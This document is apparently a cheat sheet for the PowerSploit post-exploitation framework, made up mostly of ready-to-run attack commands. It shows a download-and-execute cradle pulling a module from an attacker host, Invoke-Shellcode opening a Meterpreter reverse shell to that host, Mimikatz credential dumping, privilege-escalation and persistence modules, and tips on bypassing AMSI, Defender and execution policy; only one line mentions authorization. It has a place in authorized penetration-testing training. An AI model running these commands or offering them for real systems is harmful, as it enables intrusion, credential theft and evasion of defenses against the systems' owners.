# Introduction

+ PowerSploit is a PowerShell post-exploitation framework organized into modules.
+ Modules cover code execution, script modification, persistence, privesc, LSA dump, and reconnaissance.
+ Runs purely in PowerShell memory — no DLLs to drop — so it is light on the target filesystem.

# Commands

1. **From Kali, serve the directory to the target host:**
```bash
$ cd /usr/share/powersploit && python -m http.server 8000
```

2. **On the Windows target, import the module from your server:**
```powershell
PS C:\> IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5:8000/PowerSploit.psm1')
```

3. **Or download the repo and use Import-Module properly:**
```powershell
PS C:\> Import-Module .\PowerSploit.psm1
PS C:\> Get-Command -Module PowerSploit
```

4. **Run one of the famous CodeExecution helpers:**
```powershell
PS C:\> Invoke-Shellcode -Payload Windows/Meterpreter/Reverse_HTTP -Lhost 10.0.0.5 -Lport 443
```
+ Counter listener on your side: `msfconsole` with `windows/meterpreter/reverse_http`.

5. **Dump credentials with the Mimikatz wrapper:**
```powershell
PS C:\> Invoke-Mimikatz -DumpCreds
```

6. **Enumerate privesc opportunities:**
```powershell
PS C:\> Invoke-AllChecks
```

## Options

+ Module folders: `CodeExecution`, `Privesc`, `PowerView`, `Recon`, `Persistence`, `ScriptModification`, `Exfiltration`, `AntivirusBypass`.
+ `Invoke-Shellcode` payload options: `Windows/Meterpreter/Reverse_HTTP` and other MSF stagers.
+ `Persistence` module offers `New-UserPersistenceOption` and `New-ElevatedPersistenceOption`.
+ `PowerView` is AD-focused: `Get-NetUser`, `Get-NetGroup`, `Invoke-UserHunter`.

## Notes

+ Authorization: brilliant tool but definitely offensive; only on authorized targets.
+ Kali install: `apt install powersploit` — files at `/usr/share/powersploit/`.
+ Arch: `yay -S powersploit` from the AUR or clone ` github.com/PowerShellMafia/PowerSploit`.
+ Modern Windows Defender catches plain PowerSploit — AMSI bypass or obfuscation is often needed first.
+ Prefer `-exec bypass` PowerShell launch to avoid execution policy issues.
+ PowerSploit is in maintenance mode; recon module (PowerView) is maintained separately now.
